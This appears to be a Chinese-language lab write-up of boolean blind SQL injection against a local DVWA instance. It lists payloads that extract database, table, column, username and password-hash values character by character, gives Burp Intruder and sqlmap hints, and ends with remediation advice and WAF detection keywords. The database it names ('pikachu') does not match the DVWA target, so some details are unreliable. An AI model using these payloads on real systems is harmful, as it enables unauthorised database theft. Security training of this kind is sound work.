# DVWA SQL 盲注 Low
# 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli_blind/

# 请求

```http
GET /dvwa/vulnerabilities/sqli_blind/?id=1%27%20and%20length(database())=7%23&Submit=Submit HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
```

# payload
```
1'                                              # 无报错，返回 MISSING：说明是盲注
1'#                                             # true：闭合成功，exists in the database.
1' and 1=2#                                     # false：确认 true/false 两种响应
1' and length(database())=7#                    # true：当前库是 pikachu（7 位）
1' and substr(database(),1,1)='p'#              # 库名第一位 p，库名pikachu
1' and (select count(table_name) from information_schema.tables where table_schema='pikachu')=2#      # 2 个表
1' and length((select table_name from information_schema.tables where table_schema='pikachu' limit 1,1))=5#      # 第二个表长 5（users）
1' and substr((select table_name from information_schema.tables where table_schema='pikachu' limit 1,1),1,1)='u'#    # 表名 users
1' and (select count(column_name) from information_schema.columns where table_schema='pikachu' and table_name='users')=8#    # 列数（以实际为准）
1' and length((select column_name from information_schema.columns where table_schema='pikachu' and table_name='users' limit 0,1))=7#    # 第一列 user_id 长度 7
1' and substr((select column_name from information_schema.columns where table_schema='pikachu' and table_name='users' limit 3,1),1,1)='u'#    # 第 4 列 user
1' and (select count(*) from pikachu.users)=5#   # 5 条记录
1' and length((select user from pikachu.users limit 0,1))=5#    # admin 长度 5
1' and substr((select user from pikachu.users limit 0,1),1,1)='a'#    # 第一位 a
1' and substr((select user from pikachu.users limit 0,1),§1§,1)='§a§'#    # Burp 两个位置：位置 + 字符
1' and substr((select password from pikachu.users limit 0,1),§1§,1)='§a§'#    # 密码哈希同理，位置 1-32
```


# 关键响应

```text
true : User ID exists in the database.
false: User ID is MISSING from the database.
```

# 总结

- 盲注没有数据回显、没有报错，只能通过 true/false 两种响应判断。
- `length` 问长度，`substr` 问第几位是什么字符，`limit` 换行，`count` 问数量。
- Burp Intruder 用 Cluster Bomb：位置 1 跑字符位置，位置 2 跑候选字符。
- 手工跑通后可以再用 `sqlmap --technique=B` 提高效率。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用预编译占位，id 按整数绑定。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **最小权限**：数据库账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
4. **统一响应/错误消息**：exists / missing 用同一文案或统一错误页，减少 true/false 差异；这是纵深防御，不是根本修复。
5. **WAF/日志**：拦截 `union select`、`information_schema`、`substr`、`length` 等特征并告警，作为额外一层。